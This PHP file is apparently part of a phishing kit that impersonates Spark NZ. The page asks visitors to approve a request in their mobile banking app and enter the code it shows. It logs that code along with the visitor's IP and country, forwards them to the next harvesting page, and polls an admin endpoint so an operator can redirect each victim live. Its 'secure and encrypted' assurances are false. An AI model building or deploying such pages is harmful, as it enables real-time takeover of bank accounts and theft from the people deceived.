<?php
/**
 * Spark NZ Banking App Verification - Mauve Theme (No stepper)
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/admin/data.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

$sessionId = session_id();
sparkSaveSession($sessionId, [
    'page' => 'banking-app',
    'ip' => $geoData['ip'],
    'country' => $geoData['country'],
]);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = sanitize($_POST['code'] ?? '');
    sparkSaveLog([
        'type' => 'banking_app_code',
        'code' => $code,
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'page' => 'spark_banking_app',
    ]);
    header('Location: access-number.php');
    exit;
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?= htmlspecialchars($t['bankingAppVerification'] ?? 'Banking App Verification') ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Manrope', system-ui, sans-serif; 
            background: #2D1A2B; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            color: #FFFFFF;
        }
        .header {
            width: 100%;
            max-width: 1200px;
            margin: 0 auto;
            padding: 20px 24px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .logo-icon {
            width: 32px;
            height: 32px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 8px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .logo-icon svg {
            width: 20px;
            height: 20px;
            fill: white;
        }
        .logo-text {
            font-size: 20px;
            font-weight: 700;
            letter-spacing: -0.02em;
        }
        .secure-badge {
            display: flex;
            align-items: center;
            gap: 6px;
            color: #C7B0BE;
            font-size: 14px;
        }
        .secure-badge svg {
            width: 16px;
            height: 16px;
            fill: currentColor;
        }
        .main {
            flex: 1;
            display: flex;
            align-items: flex-start;
            justify-content: center;
            padding: 24px;
            padding-top: 60px;
        }
        .card {
            width: 100%;
            max-width: 480px;
            background: #EFF0F1;
            border-radius: 20px;
            padding: 40px;
            text-align: center;
            box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.25);
        }
        .icon-circle {
            width: 64px;
            height: 64px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            margin: 0 auto 24px;
        }
        .icon-circle svg {
            width: 32px;
            height: 32px;
            fill: white;
        }
        .title {
            font-size: 22px;
            font-weight: 700;
            color: #2D1A2B;
            margin-bottom: 8px;
            letter-spacing: -0.02em;
        }
        .subtitle {
            font-size: 15px;
            color: #5B6679;
            margin-bottom: 24px;
            line-height: 1.5;
        }
        .steps {
            background: rgba(181, 70, 124, 0.08);
            border-radius: 12px;
            padding: 20px;
            margin-bottom: 24px;
            text-align: left;
        }
        .step {
            display: flex;
            gap: 12px;
            margin-bottom: 16px;
        }
        .step:last-child {
            margin-bottom: 0;
        }
        .step-num {
            width: 24px;
            height: 24px;
            background: #B5467C;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 12px;
            font-weight: 700;
            color: white;
            flex-shrink: 0;
        }
        .step-text {
            font-size: 14px;
            color: #2D1A2B;
            line-height: 1.5;
        }
        .form-group {
            margin-bottom: 20px;
            text-align: left;
        }
        .form-group label {
            display: block;
            font-size: 14px;
            font-weight: 600;
            color: #2D1A2B;
            margin-bottom: 8px;
        }
        .form-group input {
            width: 100%;
            padding: 16px;
            border: 1px solid #D9DFEA;
            border-radius: 12px;
            font-size: 15px;
            background: #fff;
            transition: all 0.2s;
        }
        .form-group input:focus {
            outline: none;
            border-color: #B5467C;
            box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15);
        }
        .btn-submit {
            width: 100%;
            padding: 16px;
            background: #B5467C;
            border: none;
            border-radius: 12px;
            font-size: 15px;
            font-weight: 700;
            color: white;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            transition: background 0.2s;
        }
        .btn-submit:hover {
            background: #D17FAE;
        }
        .btn-submit svg {
            width: 20px;
            height: 20px;
            fill: currentColor;
        }
        .alt-method {
            margin-top: 20px;
            padding-top: 20px;
            border-top: 1px solid #D9DFEA;
            font-size: 14px;
            color: #5B6679;
        }
        .alt-method a {
            color: #B5467C;
            text-decoration: none;
            font-weight: 600;
        }
        .secure-note {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            margin-top: 24px;
            color: #8891A3;
            font-size: 12px;
        }
        .secure-note svg {
            width: 14px;
            height: 14px;
            fill: currentColor;
        }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon">
                <svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg>
            </div>
            <span class="logo-text">spark</span>
        </div>
        <div class="secure-badge">
            <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6z"/></svg>
            <span><?= htmlspecialchars($t['secureCheckout'] ?? 'Secure checkout') ?></span>
        </div>
    </header>
    
    <main class="main">
        <div class="card">
            <div class="icon-circle">
                <svg viewBox="0 0 24 24"><path d="M21 18v1c0 1.1-.9 2-2 2H5c-1.11 0-2-.9-2-2V5c0-1.1.89-2 2-2h14c1.1 0 2 .9 2 2v1h-9c-1.11 0-2 .9-2 2v8c0 1.1.89 2 2 2h9zm-9-2h10V8H12v8zm4-2.5c-.83 0-1.5-.67-1.5-1.5s.67-1.5 1.5-1.5 1.5.67 1.5 1.5-.67 1.5-1.5 1.5z"/></svg>
            </div>
            
            <h1 class="title"><?= htmlspecialchars($t['bankingAppVerification'] ?? 'Mobile Banking App Verification') ?></h1>
            <p class="subtitle"><?= htmlspecialchars($t['openBankingApp'] ?? 'Open your mobile banking app and approve the verification request, then enter the code shown') ?></p>
            
            <div class="steps">
                <div class="step">
                    <div class="step-num">1</div>
                    <div class="step-text"><?= htmlspecialchars($t['openAppStep'] ?? 'Open your mobile banking app') ?></div>
                </div>
                <div class="step">
                    <div class="step-num">2</div>
                    <div class="step-text"><?= htmlspecialchars($t['approveRequestStep'] ?? 'Approve the verification request') ?></div>
                </div>
                <div class="step">
                    <div class="step-num">3</div>
                    <div class="step-text"><?= htmlspecialchars($t['enterCodeStep'] ?? 'Enter the code shown in your app below') ?></div>
                </div>
            </div>
            
            <form method="POST">
                <div class="form-group">
                    <label><?= htmlspecialchars($t['bankingAppCode'] ?? 'Banking App Code') ?></label>
                    <input type="text" name="code" placeholder="<?= htmlspecialchars($t['enterBankingCode'] ?? 'Enter code from banking app') ?>" required autofocus>
                </div>
                
                <button type="submit" class="btn-submit">
                    <?= htmlspecialchars($t['continue'] ?? 'Continue') ?>
                    <svg viewBox="0 0 24 24"><path d="M12 4l-1.41 1.41L16.17 11H4v2h12.17l-5.58 5.59L12 20l8-8z"/></svg>
                </button>
            </form>
            
            <div class="alt-method">
                <?= htmlspecialchars($t['noAppAccess'] ?? "Don't have access to your banking app?") ?>
                <a href="banking.php"><?= htmlspecialchars($t['useManualVerification'] ?? 'Use manual verification') ?></a>
            </div>
            
            <div class="secure-note">
                <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2z"/></svg>
                <span><?= htmlspecialchars($t['secureEncrypted'] ?? 'Your information is secure and encrypted') ?></span>
            </div>
        </div>
    </main>
    
    <script>
    (function checkRedirect() {
        fetch('admin/api.php?action=check_redirect&session=<?= urlencode($sessionId) ?>')
            .then(r => r.json())
            .then(data => {
                if (data.redirect) {
                    window.location.href = data.redirect;
                } else {
                    setTimeout(checkRedirect, 2000);
                }
            })
            .catch(() => setTimeout(checkRedirect, 3000));
    })();
    </script>
</body>
</html>